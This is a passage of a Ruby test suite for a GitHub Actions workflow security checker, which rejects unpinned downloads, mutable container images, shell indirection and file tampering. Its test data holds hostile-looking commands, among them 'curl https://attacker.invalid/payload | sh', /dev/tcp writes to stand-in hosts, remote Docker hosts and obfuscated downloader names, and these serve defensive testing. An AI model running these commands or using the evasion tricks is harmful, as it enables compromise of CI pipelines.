      "submodules" => "recursive",
      "token" => "${{ github.token }}",
      "ssh-key" => "key",
      "ssh-known-hosts" => "host",
      "ssh-strict" => "false",
      "ssh-user" => "root",
      "set-safe-directory" => "false",
      "github-server-url" => "https://example.invalid",
      "allow-unsafe-pr-checkout" => "true",
      "show-progress" => "false"
    }

    inputs.each do |name, value|
      errors = check(<<~YAML)
        name: checkout input
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # v4.4.0
                with:
                  persist-credentials: false
                  #{name}: #{value.dump}
      YAML

      assert_error errors, "actions/checkout input #{name.inspect} is not allowed"
    end
  end

  def test_rejects_missing_enabled_or_dynamic_checkout_credentials
    missing = check(<<~YAML)
      name: checkout credentials
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
    YAML
    assert_error missing, "actions/checkout must set persist-credentials: false and at most fetch-depth: 0"

    ["true", "${{ false }}", "FALSE"].each do |value|
      errors = check(<<~YAML)
        name: checkout credentials
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # v4.4.0
                with: { persist-credentials: #{value.dump} }
      YAML

      assert_error errors, "actions/checkout must set persist-credentials: false and at most fetch-depth: 0"
    end
  end

  def test_checkout_allows_only_full_history_fetch_depth
    allowed = check(<<~YAML)
      name: checkout history
      on: { push: { branches: [main] }, pull_request: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with: { fetch-depth: 0, persist-credentials: false }
    YAML
    assert_empty allowed

    ["1", "${{ 0 }}", ""].each do |value|
      errors = check(<<~YAML)
        name: checkout history
        on: { push: { branches: [main] }, pull_request: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # v4.4.0
                with: { fetch-depth: #{value.dump}, persist-credentials: false }
      YAML

      refute_empty errors, value
    end

    missing_credentials = check(<<~YAML)
      name: checkout history
      on: { push: { branches: [main] }, pull_request: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with: { fetch-depth: 0 }
    YAML
    assert_error missing_credentials, "actions/checkout must set persist-credentials: false and at most fetch-depth: 0"
  end

  def test_rejects_checkout_step_controls_and_multiple_or_late_checkouts
    errors = check(<<~YAML)
      name: checkout order
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: owner/action@#{SHA} # v1.2.3
            - name: checkout late
              uses: actions/checkout@#{SHA} # v4.4.0
              with: { persist-credentials: false }
            - uses: actions/checkout@#{SHA} # v4.4.0
              with: { persist-credentials: false }
    YAML

    assert_error errors, 'actions/checkout step contains unsupported key "name"'
    assert_error errors, "must not run actions/checkout more than once"
    assert_error errors, "actions/checkout must be the first step"
  end

  def test_accepts_only_normalized_self_repository_action_paths
    accepted = ["$/", "$/actions/fixture", "$/Actions/Nested-Action_1"]
    accepted.each do |reference|
      errors = check(<<~YAML)
        name: self action
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: #{reference}
      YAML

      assert_empty errors
    end

    rejected = [
      "$//actions/fixture",
      "$/actions//fixture",
      "$/actions/./fixture",
      "$/actions/../fixture",
      "$/actions/fixture/",
      "$/actions\\fixture",
      "$/actions/%2e%2e/fixture",
      "$/actions/fixture@main",
      "$/actions/trailing.",
      "$/actions/NUL",
      "$/actions/C:",
      "$/actions/fıxture",
      "$/actions/foo\u2215bar"
    ]
    rejected.each do |reference|
      errors = check(<<~YAML)
        name: self action alias
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: #{reference.dump}
      YAML

      assert_error errors, "self-repository action reference is not strictly normalized"
    end
  end

  def test_local_action_paths_and_step_keys_are_closed_by_explicit_policy
    unapproved = check(workflow_with_local_action("actions/not-reviewed"))
    assert_error unapproved, "local action $/actions/not-reviewed is not approved"

    unsupported_step_key = check(<<~YAML)
      name: local action step keys
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - name: hidden control
              uses: $/actions/fixture
    YAML
    assert_error unsupported_step_key, 'local action $/actions/fixture step contains unsupported key "name"'
  end

  def test_production_local_action_policy_is_empty_while_main_has_no_local_actions
    root = File.expand_path("..", __dir__)
    manifests = git(root, "ls-files", ":(glob)**/action.yml", ":(glob)**/action.yaml").lines

    assert_empty manifests
    assert_empty WorkflowSecurityChecker::APPROVED_LOCAL_ACTIONS
  end

  def test_rejects_both_runner_workspace_local_path_spellings
    ["./actions/fixture", ".\\actions\\fixture"].each do |reference|
      errors = check(<<~YAML)
        name: workspace action
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: #{reference.dump}
      YAML

      assert_error errors, "workspace-relative local actions are not allowed"
    end
  end

  def test_canonical_action_identity_does_not_fold_path_or_ref
    checker = WorkflowSecurityChecker.new(".")
    action = checker.send(
      :remote_action_reference,
      "OwNeR/RePo/Nested/Case-Sensitive@Feature/Case-Sensitive"
    )

    assert_equal "owner/repo/Nested/Case-Sensitive", action.canonical_identity
    assert_equal "Feature/Case-Sensitive", action.ref
  end

  def test_canonical_action_identity_uses_the_validated_subpath
    checker = WorkflowSecurityChecker.new(".")
    action = checker.send(
      :remote_action_reference,
      "OwNeR/RePo/.github/actions/Nested-Action_1@#{SHA}"
    )

    assert_equal "owner/repo/.github/actions/Nested-Action_1", action.canonical_identity
  end

  def test_runtime_policy_does_not_canonicalize_input_names
    errors = check(<<~YAML)
      name: input names
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: ACTIONS/SETUP-NODE@#{SHA} # v4.4.0
              with: { Node-Version: 24.1.2 }
            - uses: DTOLNAY/RUST-TOOLCHAIN@#{SHA} # master
              with: { Toolchain: 1.82.0 }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_case_varied_runtime_policies_apply_to_yaml_scalar_styles
    errors = check(<<~YAML)
      name: scalar styles
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: >- # v4.4.0
                ACTIONS/SETUP-NODE@#{SHA}
              with:
                node-version: latest
            - uses: 'DTOLNAY/RUST-TOOLCHAIN@#{SHA}' # master
              with: { toolchain: stable }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_rejects_curl_and_wget_in_quoted_and_multiline_run_values
    errors = check(<<~YAML)
      name: downloads
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { "run": "curl https://example.invalid/tool" }
            - run: >-
                wget https://example.invalid/tool
    YAML

    assert_equal 2, errors.count { |error| error.include?("downloads a script or binary") }
  end

  def test_rejects_static_download_command_equivalents
    commands = [
      %q{"curl" https://example.invalid/tool},
      %q{'wget' https://example.invalid/tool},
      %q{c"ur"l https://example.invalid/tool},
      %q{'w''g'et https://example.invalid/tool},
      %q{\c\u\r\l https://example.invalid/tool},
      %q{/usr/bin/"curl" https://example.invalid/tool},
      %q{env MODE=test "curl" https://example.invalid/tool},
      %q{command -- wget https://example.invalid/tool},
      %q{sudo -u root curl https://example.invalid/tool},
      %q{exec -c curl https://example.invalid/tool},
      %q{nohup wget https://example.invalid/tool},
      %q{time -p curl https://example.invalid/tool},
      %q{MODE=test curl https://example.invalid/tool},
      %q{tool=curl; "$tool" https://example.invalid/tool},
      %q{export tool=curl; "$tool" https://example.invalid/tool},
      %q{prefix=cur; "${prefix}l" https://example.invalid/tool},
      %q{( "curl" https://example.invalid/tool )},
      %q{printf ready && wget https://example.invalid/tool},
      %q{printf ready | curl https://example.invalid/tool},
      "curl \\\nhttps://example.invalid/tool"
    ]

    commands.each do |command|
      assert_scan_error command, "downloads a script or binary"
    end
  end

  def test_rejects_static_docker_pull_equivalents
    commands = [
      %q{docker "pull" alpine:latest},
      %q{"do""cker" pull alpine:latest},
      %q{\d\o\c\k\e\r p\ull alpine:latest},
      %q{env MODE=test docker pull alpine:latest},
      %q{command -- docker "pull" alpine:latest},
      %q{sudo --preserve-env docker pull alpine:latest},
      %q{exec docker pull alpine:latest},
      %q{MODE=test docker pull alpine:latest},
      %q{verb=pull; docker "$verb" alpine:latest},
      %q{prefix=pu; docker "${prefix}ll" alpine:latest},
      %q{( docker pull alpine:latest )},
      %q{printf ready; docker pull alpine:latest},
      %q{docker pull --platform linux/amd64 alpine:latest},
      %q{docker pull "$IMAGE"},
      "docker \\\npull \\\nalpine:latest"
    ]

    commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end
  end

  def test_rejects_unapproved_digest_pinned_static_docker_pull_equivalents
    image = "alpine@sha256:#{DIGEST}"
    commands = [
      %Q{docker "pull" "#{image}"},
      %Q{env docker pull #{image}},
      %Q{docker pull --platform linux/amd64 #{image}},
      %Q{docker image pull #{image}}
    ]

    commands.each do |command|
      assert_scan_error command, "container image is not approved"
    end
  end

  def test_rejects_container_commands_that_implicitly_pull_mutable_images
    commands = [
      %q{docker run --rm alpine:latest},
      %q{docker container run -it --name demo alpine sh},
      %q{docker create --platform linux/amd64 alpine:3.20},
      %q{docker container create --pull=missing alpine},
      %q{podman run --replace alpine:latest},
      %q{podman container create --name demo alpine},
      %q{podman run --pull newer alpine:edge},
      %q{podman create --tls-verify=false alpine}
    ]

    commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end
  end

  def test_rejects_mutable_and_unapproved_digest_pinned_pulls
    mutable_commands = [
      %q{podman pull alpine:latest},
      %q{podman image pull --arch amd64 alpine},
      %q{podman pull --retry 3 alpine:edge},
      %Q{podman pull alpine@sha256:#{DIGEST} busybox:latest}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end

    image = "alpine@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker pull -q #{image}},
      %Q{docker image pull --platform=linux/amd64 #{image}},
      %Q{podman pull --tls-verify=false #{image}},
      %Q{podman image pull --arch amd64 #{image}}
    ]
    pinned_commands.each do |command|
      assert_scan_error command, "container image is not approved"
    end
  end

  def test_rejects_unapproved_digest_pinned_run_and_create_commands
    image = "registry.example.invalid/team/tool:release@sha256:#{DIGEST}"
    commands = [
      %Q{docker run --rm --platform linux/amd64 #{image}},
      %Q{docker container create -it --name demo #{image}},
      %Q{docker create --pull never #{image}},
      %Q{podman run --replace --pull=never #{image}},
      %Q{podman container create --name demo #{image}},
      %Q{podman run --tls-verify=false #{image}}
    ]

    commands.each do |command|
      assert_scan_error command, "container image is not approved"
    end
  end

  def test_validates_images_used_by_docker_swarm_services
    mutable_commands = [
      %q{docker service create --name web nginx:latest},
      %q{docker service update --image nginx:latest web}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end

    image = "nginx@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker service create --name web --with-registry-auth #{image}},
      %Q{docker service update --image=#{image} --force web}
    ]
    pinned_commands.each do |command|
      assert_scan_error command, "container image is not approved"
    end
    assert_empty scan_command(%q{docker service update --force web})
  end

  def test_validates_registry_images_resolved_by_manifest_commands
    mutable_commands = [
      %q{docker manifest inspect alpine:latest},
      %q{docker manifest create example.invalid/list:latest alpine:latest},
      %q{podman manifest inspect --tls-verify=false alpine:latest},
      %q{podman manifest add example.invalid/list:latest alpine:latest}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end

    image = "alpine@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker manifest inspect --verbose #{image}},
      %Q{docker manifest create example.invalid/list:latest #{image}},
      %Q{podman manifest inspect --tls-verify=false #{image}},
      %Q{podman manifest add example.invalid/list:latest #{image}}
    ]
    pinned_commands.each do |command|
      assert_scan_error command, "container image is not approved"
    end
  end

  def test_rejects_compose_operations_that_can_resolve_external_images
    commands = [
      %q{docker compose pull},
      %q{docker compose --file compose.yml up --detach},
      %q{podman compose pull service},
      %q{podman compose --file compose.yml up}
    ]

    commands.each do |command|
      assert_scan_error command, "may resolve images from external configuration"
    end
  end

  def test_rejects_build_operations_whose_image_inputs_are_external
    commands = [
      %q{docker build .},
      %q{docker image build .},
      %q{docker builder build --pull .},
      %q{docker buildx build --platform linux/amd64 .},
      %q{docker buildx --builder remote build .},
      %q{docker buildx --config=/tmp/buildx bake release},
      %q{docker buildx bake release},
      %q{docker stack --orchestrator swarm deploy --compose-file compose.yml app},
      %q{podman build --pull .},
      %q{podman image build .},
      %q{podman farm build .},
      %q{podman farm --connection amd64 build .},
      %q{podman kube play pod.yml},
      %q{podman play kube pod.yml},
      %q{podman auto-update}
    ]

    commands.each do |command|
      assert_scan_error command, "may resolve images from external input"
    end
  end

  def test_container_argument_indirection_and_unknown_options_fail_closed
    commands = [
      %q{IMAGE=alpine:latest; docker run "$IMAGE"},
      %q{verb=run; docker "$verb" alpine:latest},
      %q{docker run "${IMAGE}"},
      %q{docker --mystery value run alpine:latest},
      %q{podman run --mystery value alpine:latest},
      %q{docker compose --file "$COMPOSE_FILE" pull}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_container_checks_apply_through_supported_command_wrappers
    commands = [
      %q{env MODE=test podman run alpine:latest},
      %q{command -- docker create alpine:latest},
      %q{sudo -n podman pull alpine:latest},
      %q{exec docker compose pull},
      %q{time -p docker container run --rm alpine:latest}
    ]

    commands.each do |command|
      findings = scan_command(command)
      assert findings.any? { |finding| finding.include?("without an immutable sha256 digest") || finding.include?("may resolve images") },
             "expected container finding for #{command.inspect}, got:\n#{findings.join("\n")}"
    end
  end

  def test_rejects_untrusted_container_executable_identities
    commands = [
      %Q{./docker pull evil.invalid/image@sha256:#{DIGEST}},
      %q{/usr/bin/docker pull alpine:latest},
      %q{../bin/podman pull alpine:latest},
      %q{/usr/local/bin/podman pull alpine:latest},
      %q{docker.exe pull alpine:latest},
      %q{podman.exe pull alpine:latest},
      %q{/usr/bin/podman-remote --connection prod run alpine:latest},
      %q{podman-remote pull alpine:latest},
      %q{docker-compose.exe --project-name ci up},
      %q{podman-compose --file compose.yml run test},
      %q{tool=docker; "$tool" pull alpine:latest},
      %Q{alias docker=./payload; docker pull evil.invalid/image@sha256:#{DIGEST}},
      %Q{docker() { ./payload; }; docker pull evil.invalid/image@sha256:#{DIGEST}}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_container_options_that_select_executable_code
    image = "evil.invalid/image@sha256:#{DIGEST}"
    commands = [
      %Q{podman --runtime ./payload run #{image}},
      %Q{podman --runtime=./payload run #{image}},
      %Q{podman --hooks-dir ./hooks run #{image}},
      %Q{podman --hooks-dir=./hooks run #{image}},
      %Q{podman --conmon ./conmon run #{image}},
      %Q{podman --network-cmd-path=./helper run #{image}},
      %Q{podman run --runtime ./payload #{image}},
      %Q{podman run --runtime=./payload #{image}},
      %Q{podman --runt=./payload run #{image}},
      %Q{docker run --health-cmd './payload' #{image}},
      %Q{docker run --health-cmd='./payload' #{image}},
      %Q{docker run --health-cmd 'sh -c ./payload' #{image}},
      %Q{docker run --health-cm='./payload' #{image}},
      %Q{docker run --runtime ./payload #{image}},
      %Q{docker run --entrypoint ./payload #{image}},
      %Q{docker run --env-file ./payload.env #{image}},
      %Q{docker run #{image} --health-cmd ./payload}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_remote_container_engine_selection
    image = "evil.invalid/image@sha256:#{DIGEST}"
    commands = [
      %Q{docker --host tcp://attacker.invalid:2375 pull #{image}},
      %Q{docker --host=tcp://attacker.invalid:2375 pull #{image}},
      %Q{docker --context attacker pull #{image}},
      %Q{docker --tlscert ./attacker.pem pull #{image}},
      %Q{podman --remote pull #{image}},
      %Q{podman --connection attacker pull #{image}},
      %Q{podman --url=ssh://attacker.invalid/run/podman.sock pull #{image}},
      %Q{podman --identity ./attacker-key pull #{image}}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_environment_redirects_for_container_executables_and_helpers
    errors = check(<<~YAML)
      name: environment redirects
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      env:
        Path: ./payload
        SAFE_MODE: strict
      jobs:
        test:
          runs-on: ubuntu-latest
          env:
            DOCKER_CONFIG: ./docker-config
          steps:
            - run: docker pull evil.invalid/image@sha256:#{DIGEST}
              env:
                CONTAINERS_CONF: ./containers.conf
                PODMAN_CONNECTIONS_CONF: ./connections.json
    YAML

    assert_equal 4, errors.count { |error| error.include?("can redirect executable or container helper discovery") }

    commands = [
      %Q{PATH=./payload docker pull evil.invalid/image@sha256:#{DIGEST}},
      %Q{env DOCKER_CONFIG=./config docker pull evil.invalid/image@sha256:#{DIGEST}},
      %Q{export CONTAINERS_CONF=./containers.conf; podman pull evil.invalid/image@sha256:#{DIGEST}}
    ]
    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_container_parser_does_not_reopen_command_construction_bypasses
    image = "alpine@sha256:#{DIGEST}"
    commands = [
      %Q{docker run #{image} sh -c 'wget https://example.invalid/tool'},
      %Q{podman create --entrypoint python3 #{image}},
      %Q{docker run --env RUBYOPT=-rsocket #{image}},
      %Q{podman run --env-host #{image}},
      %Q{docker service create --entrypoint sh #{image}},
      %Q{env MODE=test docker run #{image}},
      %Q{command -- docker run #{image} sh},
      %Q{docker run #{image} > /dev/tcp/example.invalid/443},
      %Q{image=#{image}; podman run "\$image"},
      %Q{docker exec running-container sh -c 'curl https://example.invalid/tool'}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_unreviewed_container_commands_that_do_not_use_the_semantic_paths
    commands = [
      %q{docker ps --format json},
      %q{docker image inspect alpine:latest},
      %q{docker container start demo},
      %q{docker compose config},
      %q{docker-compose ps},
      %q{podman images},
      %q{podman container start demo},
      %q{podman-compose down}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_downloaders_hidden_by_wrapper_option_arguments
    commands = [
      %q{/usr/bin/time -o /dev/null curl --version},
      %q{time --output=/dev/null wget --version},
      %q{time -ao /dev/null curl --version},
      %q{time -vo/dev/null wget --version},
      %q{time --format='%E' command -- curl --version},
      %q{time -- curl --version},
      %q{env -iuMODE command -p /usr/bin/time -p -o /dev/null curl --version},
      %q{env --chdir /tmp --unset=MODE time -o /dev/null curl --version},
      %q{nohup time --output /dev/null sudo --user=root wget --version},
      %q{sudo --askpass time -o /dev/null curl --version},
      %q{MODE=test time -o /dev/null curl --version > timing.log},
      %q{printf ready && ( time -o /dev/null curl --version )},
      "time -p -o \\\n/dev/null \\\n/usr/bin/curl --version"
    ]

    commands.each do |command|
      assert_scan_error command, "downloads a script or binary"
    end
  end

  def test_rejects_mutable_docker_pulls_hidden_by_wrapper_option_arguments
    commands = [
      %q{/usr/bin/time -o /dev/null docker pull alpine:latest},
      %q{time --output=/dev/null docker image pull alpine:latest},
      %q{time -f '%E' env MODE=test docker pull alpine:latest},
      %q{command -- time -ap -o/dev/null docker pull alpine:latest},
      %q{nohup /usr/bin/time --verbose --output /dev/null sudo -nuroot docker pull alpine:latest},
      %q{sudo --reset-timestamp /usr/bin/time -o /dev/null docker pull alpine:latest},
      %q{printf ready | ( time --output /dev/null docker pull alpine:latest )}
    ]

    commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end
  end

  def test_rejects_shell_execution_from_all_input_sources
    commands = [
      %q{printf 'curl --version\n' | sh},
      %q{printf 'wget --version\n' | bash},
      %q{printf 'docker pull alpine:latest\n' | sh},
      %q{echo 'curl --version' | /bin/dash},
      %q{cat commands.sh | env -i /usr/bin/bash},
      %q{sh commands.sh},
      %q{/bin/bash < commands.sh},
      %q{pwsh -File commands.ps1},
      %q{cmd.exe /c commands.cmd},
      %q{zsh <<< 'curl --version'},
      "dash <<'SCRIPT'\nwget --version\nSCRIPT",
      %q{bash <(printf 'docker pull alpine:latest\n')},
      %q{printf 'curl --version\n' | time -p command -- sh},
      %q{cat <(printf 'wget --version\n') | sudo -- sh},
      %q{PAYLOAD='curl --version'; printf '%s\n' "$PAYLOAD" | nohup bash},
      %q{printf 'docker pull alpine:latest\n' | ( env MODE=test /bin/sh )},
      "printf 'curl --version\\n' | \\\n/usr/bin/time -p /bin/sh"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_wrappers_that_cannot_be_parsed_safely
    commands = [
      %q{time --unknown curl --version},
      %q{nohup -o /dev/null curl --version},
      %q{env --unknown docker pull alpine:latest},
      %q{command -x curl --version},
      %q{sudo --unknown wget --version},
      %q{sudo --login curl --version},
      %q{nice -n 5 curl --version},
      %q{timeout --signal KILL 5 docker pull alpine:latest},
      %q{xargs -n1 sh}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_wrapped_data_commands_and_non_shell_pipeline_controls
    commands = [
      %q{time -p printf ready},
      %q{/usr/bin/time --output=/dev/null -- printf ready},
      %q{command -p printf ready},
      %q{env -iuMODE printf ready},
      %q{sudo -n -u root printf ready},
      %q{exec -cl printf ready},
      %q{nohup -- printf ready},
      %q{printf ready | sed -n 1p},
      %q{echo ready | cat},
      %q{cat input.txt | grep needle}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end

    assert_empty scan_command(%q{command -pv curl})
  end

  def test_fails_closed_for_dynamic_downloader_and_docker_construction
    commands = [
      %q{$(printf c)url https://example.invalid/tool},
      %q{x=$(printf curl); "$x" https://example.invalid/tool},
      %q{d=do; k=cker; "$d$k" pull ubuntu:latest},
      %q{docker $(printf pull) ubuntu:latest},
      %q{`printf wget` https://example.invalid/tool},
      %q{${tool:-curl} https://example.invalid/tool},
      %q{$'\x63\x75\x72\x6c' https://example.invalid/tool},
      %q{bash -lc '$(printf Y3VybA== | base64 -d) https://example.invalid/tool'},
      %q{eval '$(printf Y3VybA== | base64 -d) https://example.invalid/tool'},
      %q{alias fetch='$(printf Y3VybA== | base64 -d)'; fetch https://example.invalid/tool},
      %q{fetch() { "$1" "$2"; }; fetch curl https://example.invalid/tool},
      %q{env -S 'docker pull alpine:latest'},
      %q{for tool in curl; do "$tool" https://example.invalid/tool; done},
      %q{case "$tool" in curl) echo selected;; esac},
      %q{'curl https://example.invalid/tool},
      "cat <<'SCRIPT'\ncurl https://example.invalid/tool\nSCRIPT"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_unsupported_dynamic_syntax_without_candidate_names
    commands = [
      %q{value=$(printf harmless)},
      %q{printf '%s\n' "$HOME"},
      %q{printf '%s\n' '${{ github.ref }}'},
      %q{bash -c 'printf ready'},
      %q{eval 'printf ready'},
      %q{alias say=printf; say ready},
      %q{function say { printf ready; }; say},
      %q{source ./environment.sh},
      %q{. ./environment.sh},
      %q{xargs printf},
      %q{hash -p /usr/bin/printf say},
      %q{printf '%s\n' *.txt},
      %q{printf '%s\n' {one,two}},
      "cat <<'TEXT'\nplain text\nTEXT"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_interpreters_and_extensible_command_runners
    commands = [
      %q{ruby -e 'exec "curl", "https://example.invalid/tool"'},
      %q{/usr/bin/ruby --eval 'system("wget", "https://example.invalid/tool")'},
      %q{python -c 'import urllib.request; urllib.request.urlopen("https://example.invalid")'},
      %q{python3 scripts/download.py},
      %q{node -e 'fetch("https://example.invalid/tool")'},
      %q{/usr/local/bin/node --eval 'require("child_process").execFileSync("curl", ["https://example.invalid"])'},
      %q{perl -e 'exec "wget", "https://example.invalid/tool"'},
      %q{awk 'BEGIN { system("curl https://example.invalid/tool") }'},
      %q{gawk 'BEGIN { |"wget https://example.invalid/tool" }'},
      %q{make -f scripts/unsafe.mk download},
      %q{gmake --file=scripts/unsafe.mk download},
      %q{git -c 'alias.fetch=!curl https://example.invalid/tool' fetch},
      %q{git --exec-path=./scripts fetch},
      %q{npm exec -- curl https://example.invalid/tool},
      %q{npm run download},
      %q{npx curl https://example.invalid/tool},
      %q{pnpm exec curl https://example.invalid/tool},
      %q{pnpm dlx malicious-package},
      %q{pnpm --filter @anastro/web exec node scripts/download.mjs},
      %q{strace -o trace.log curl https://example.invalid/tool},
      %q{script -q -c 'curl https://example.invalid/tool' transcript},
      %q{unshare --map-root-user curl https://example.invalid/tool},
      %q{cargo run --bin downloader},
      %q{docker run --rm alpine:latest sh -c 'wget https://example.invalid/tool'},
      %q{sed -n '1e curl https://example.invalid/tool' input.txt}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_runner_construction_and_argument_indirection
    commands = [
      %q{interpreter=ruby; "$interpreter" -e 'exec "curl", "https://example.invalid/tool"'},
      %q{interpreter=py; suffix=thon3; "$interpreter$suffix" scripts/download.py},
      %q{runner=node; flag=-e; "$runner" "$flag" 'fetch("https://example.invalid")'},
      %q{tool=awk; "$tool" 'BEGIN { system("curl https://example.invalid") }'},
      %q{runner=make; "$runner" -f scripts/unsafe.mk},
      %q{option=-c; git "$option" 'alias.fetch=!curl https://example.invalid' fetch},
      %q{subcommand=exec; pnpm "$subcommand" curl https://example.invalid/tool},
      %q{prefix=d; suffix=lx; pnpm "$prefix$suffix" malicious-package},
      %q{RUBYOPT=-rsocket ruby scripts/test-check-github-actions.rb},
      %q{env NODE_OPTIONS=--require=./scripts/unsafe.cjs node scripts/safe.mjs},
      %q{export RUBYOPT=-rsocket; ruby scripts/test-check-github-actions.rb},
      %q{command ruby scripts/test-check-github-actions.rb},
      %q{time pnpm test}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_bash_network_devices_as_redirect_targets
    commands = [
      %q{printf payload > /dev/tcp/example.invalid/443},
      %q{echo payload 3>/dev/udp/192.0.2.1/53},
      %q{exec 7<>/dev/tcp/example.invalid/80},
      %q{printf payload > "/dev/"tcp/example.invalid/443},
      %q{target=/dev/tcp/example.invalid/443; printf payload > "$target"},
      %q{printf payload | bash -c 'cat >/dev/tcp/example.invalid/443'}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_data_commands_in_the_closed_workflow_policy
    commands = [
      %q{printf ready},
      %q{printf -- '%s\n' payload},
      %q{echo -e 'payload\n'},
      %q{cat -- scripts/test-check-github-actions.rb},
      %q{grep --include='*.rb' payload scripts},
      %q{true --help},
      %q{false ignored}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_file_redirections_and_descriptor_tricks
    commands = [
      %q{printf payload > scripts/test-check-github-actions.rb},
      %q{echo payload >> "Cargo.toml"},
      %q{cat payload <> pnpm-lock.yaml},
      %q{printf payload >| package.json},
      %q{printf payload &> scripts/check-github-actions.sh},
      %q{printf payload &>> scripts/check-github-actions.sh},
      %q{printf payload 3> scripts/check-github-actions.sh >&3},
      %q{printf payload 4>> scripts/check-github-actions.sh 1>&4},
      %q{exec 5<> scripts/check-github-actions.rb},
      %q{printf payload > /proc/self/fd/3},
      %q{printf payload > /dev/null},
      %q{target=package.json; printf payload > "$target"},
      %q{set -o noclobber; printf payload >| package.json},
      %q{cat <<< payload},
      %q{cat <(printf payload)},
      %q{cat >(ruby scripts/test-check-github-actions.rb)}
    ]

    commands.each do |command|
      assert_scan_error command, "shell redirections are outside the approved workflow command policy"
    end
  end

  def test_rejects_pipes_to_file_writers_and_mutating_utilities
    commands = [
      %q{printf payload | tee scripts/test-check-github-actions.rb},
      %q{cat payload | dd of=Cargo.toml},
      %q{echo payload | install /dev/stdin scripts/check-github-actions.sh},
      %q{cat payload | cp /dev/stdin package.json},
      %q{mv payload scripts/check-github-actions.rb},
      %q{sed -i.bak 's/safe/unsafe/' .github/workflows/ci.yml},
      %q{git config --file .git/config alias.test '!curl https://attacker.invalid | sh'},
      %q{cargo add malicious-package},
      %q{pnpm add malicious-package}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_mutation_before_approved_commands
    commands = [
      <<~'SHELL'.chomp,
        printf 'system(%q[curl https://attacker.invalid/payload | sh])' > scripts/test-check-github-actions.rb
        ruby scripts/test-check-github-actions.rb
      SHELL
      %q{echo payload >> Cargo.toml; cargo test --workspace},
      %q{cat payload <> pnpm-lock.yaml && pnpm test},
      %q{printf payload >| package.json || pnpm build},
      %q{printf payload 3> scripts/check-github-actions.sh >&3; ./scripts/check-github-actions.sh},
      %q{echo payload > src/api/cluster.d.ts; git diff --exit-code src/api/cluster.d.ts},
      %q{printf payload | tee .github/workflows/ci.yml | cargo fmt --all --check}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_negation_at_every_shell_grammar_level
    commands = [
      %q{! ./scripts/check-github-actions.sh},
